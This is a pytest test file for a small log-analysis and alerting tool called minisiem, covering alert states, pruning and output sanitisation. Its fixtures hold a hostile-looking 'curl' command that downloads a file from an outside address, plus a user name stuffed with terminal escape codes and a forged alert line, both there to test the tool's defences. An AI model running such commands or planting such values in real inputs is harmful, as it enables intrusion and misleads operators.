def test_alert_update_with_a_bad_rule(full, bad_rule, capsys):
    assert main(["alert", "update", bad_rule, RULES, "--db", full]) == 1
    out, err = capsys.readouterr()
    assert "rules that are NOT used: 1" in err and len(out.splitlines()) == 1
    assert main(["alert", "update", bad_rule, "--db", full]) == 1
    out, err = capsys.readouterr()
    assert out == "" and "events checked" not in err


def test_nobody_has_ever_looked(full, capsys):
    # "No alerts" would sound as if everything is fine.
    for command in (["list"], ["show", "1"], ["set", "1", "acknowledged"]):
        assert main(["alert", *command, "--db", full]) == 1
        out, err = capsys.readouterr()
        assert (out, err) == ("", "minisiem: 'alert update' was never used with this database\n")


def test_alert_list(attacked, log, capsys):
    assert main(["alert", "list", "--db", attacked]) == 1  # because an alert is open
    out, err = capsys.readouterr()
    lines = [line.split()[:4] for line in out.splitlines()]
    assert lines == [
        ["ALERT", "STATE", "LEVEL", "EVENTS"],
        ["3", "open", "high", "197"],
        ["2", "open", "medium", "200"],
        ["1", "open", "medium", "200"],
    ]
    what = 'SSH login after many failed ones {"source.ip": "203.0.113.50"}'
    assert out.splitlines()[1].endswith(f"2026-12-30 08:19:01   {what}")
    assert err.endswith("(UTC). Newer events: 0\n")

    main(["add", log, "--db", attacked])
    capsys.readouterr()
    assert main(["alert", "list", "--limit", "1", "--db", attacked]) == 1
    out, err = capsys.readouterr()
    assert len(out.splitlines()) == 2
    assert "Newer events: 8" in err
    assert err.endswith("minisiem: alerts that are not shown: 2. Use --limit\n")


def test_alert_states(attacked, capsys):
    def alert(*arguments):
        code = main(["alert", *arguments, "--db", attacked])
        out, err = capsys.readouterr()
        return code, out.splitlines(), err.replace("minisiem: ", "").splitlines()

    code, _, [message] = alert("set", "3", "acknowledged")
    assert code == 0
    assert message.startswith("alert 3 with 197 events is acknowledged: SSH login after many")
    assert alert("set", "3", "acknowledged") == (2, [], ["alert 3 is already acknowledged"])
    assert alert("set", "2", "closed") == (2, [], ["a closed alert needs a reason"])
    assert alert("set", "9", "open") == (2, [], ["there is no alert 9"])
    assert alert("show", "9") == (2, [], ["there is no alert 9"])
    assert alert("list")[0] == 1
    for number in ("1", "2"):
        assert alert("set", number, "closed", "--why", "a part\x1b[2J of 3")[0] == 0
    # Somebody works on the last one, so nothing is open.
    code, out, _ = alert("list")
    assert (code, len(out)) == (0, 2)
    code, out, _ = alert("list", "--all")
    assert (code, len(out)) == (0, 4)

    code, out, err = alert("show", "1")
    assert code == 0
    events = [json.loads(line) for line in out]
    assert [each["event_id"] for each in events] == list(range(3, 203))
    assert events[0]["event"]["user.name"] == "root"
    assert err[0] == (
        'alert 1, medium: Many failed SSH logins from one address {"source.ip": "203.0.113.50"}'
    )
    me = audit.terminal().who
    assert [line[20:] for line in err[1:3]] == [
        "open: 'new'",
        rf"closed by {me}: 'a part\x1b[2J of 3'",
    ]
    assert err[3:] == ["events: 200, from 2026-12-30 08:15:40 to 2026-12-30 08:18:59"]


def test_alerts_from_before_there_were_users(attacked, capsys):
    with sqlite3.connect(attacked) as db:
        db.execute("ALTER TABLE alert_history DROP COLUMN who")
    db.close()
    assert main(["alert", "show", "1", "--db", attacked]) == 0
    assert " open: 'new'" in capsys.readouterr().err


def test_a_user_name_from_an_attacker(db, tmp_path, capsys):
    event = {
        "@timestamp": "2026-12-30T08:00:00Z",
        "event.category": "process",
        "event.type": "start",
        "process.command_line": "curl -o /tmp/x http://203.0.113.9/x",
        "user.name": "\x1b[2J\n    9  closed" + "x" * 5000,
    }
    path = tmp_path / "evil.jsonl"
    path.write_text(json.dumps(event))
    main(["add", str(path), "--db", db])
    main(["alert", "update", RULES, "--db", db])
    capsys.readouterr()
    main(["alert", "list", "--db", db])
    main(["alert", "show", "1", "--db", db])
    main(["alert", "set", "1", "acknowledged", "--db", db])
    out, err = capsys.readouterr()
    assert (out + err).isascii() and "\x1b" not in out + err
    first = out.splitlines()[1]
    assert first.endswith("xxx...") and len(first) < 350


def test_prune_and_alerts(attacked, capsys, monkeypatch):
    main(["alert", "set", "1", "closed", "--why", "done", "--db", attacked])
    monkeypatch.setattr(cli, "now", lambda: datetime(2036, 1, 1, tzinfo=UTC))
    capsys.readouterr()
    assert main(["prune", "--days", "30", "--db", attacked]) == 0
    assert capsys.readouterr().err.splitlines() == [
        "minisiem: 1 closed alerts deleted",
        "minisiem: 2 alerts of this age are not closed, so they stay, with their names",
        "minisiem: 1 entries of the audit log deleted",
        "minisiem: 204 events deleted",
    ]
    assert main(["alert", "show", "2", "--db", attacked]) == 0
    out, err = capsys.readouterr()
    assert out == "" and "events that 'prune' has deleted: 200" in err


def run(*arguments, **options):
    command = [sys.executable, "-m", "minisiem", *arguments]
    return subprocess.run(command, capture_output=True, text=True, **options)  # noqa: S603


def test_as_a_real_program(db, log):
    assert run("add", log, "--db", db).returncode == 1
    found = run("search", "curl", "--db", db)
    assert (found.returncode, found.stderr) == (0, "")
    assert json.loads(found.stdout)["process.pid"] == 5120
    assert run("--version").stdout.strip() == "0.1.0"


@pytest.mark.parametrize(
    "command",
    [
        ["search", "--limit", "1000"],
        ["detect", RULES],
        ["alert", "update", RULES],
        ["alert", "show", "1"],
    ],
)
@pytest.mark.parametrize("events", [1, 1000])  # less and more than the buffer of Python
def test_a_reader_that_stops_early(db, tmp_path, monkeypatch, events, command):
    monkeypatch.delenv("PYTHONUNBUFFERED", raising=False)
    many = tmp_path / "many.jsonl"
    event = {"@timestamp": "2026-12-30T08:00:00Z", "message": "x" * 1000}
    start = {"event.category": "process", "event.type": "start"}
    line = json.dumps({**event, **start, "process.command_line": "curl -o /tmp/x"})
    many.write_text((line + "\n") * events)
    main(["add", str(many), "--db", db])
    if "show" in command:
        main(["alert", "update", RULES, "--db", db])
    read_end, write_end = os.pipe()
    os.close(read_end)  # as after "| head", when head has seen enough
    program = [sys.executable, "-m", "minisiem", *command, "--db", db]
    stopped = subprocess.run(program, stdout=write_end, stderr=subprocess.PIPE)  # noqa: S603
    os.close(write_end)
    assert stopped.returncode == 0 and b"Error" not in stopped.stderr


def test_without_standard_error(db, log):
    script = f'"{sys.executable}" -m minisiem add "{log}" --db "{db}" 2>&-'
    closed = subprocess.run(script, shell=True, stdout=subprocess.PIPE, text=True)  # noqa: S602
    assert (closed.returncode, closed.stdout) == (1, "")
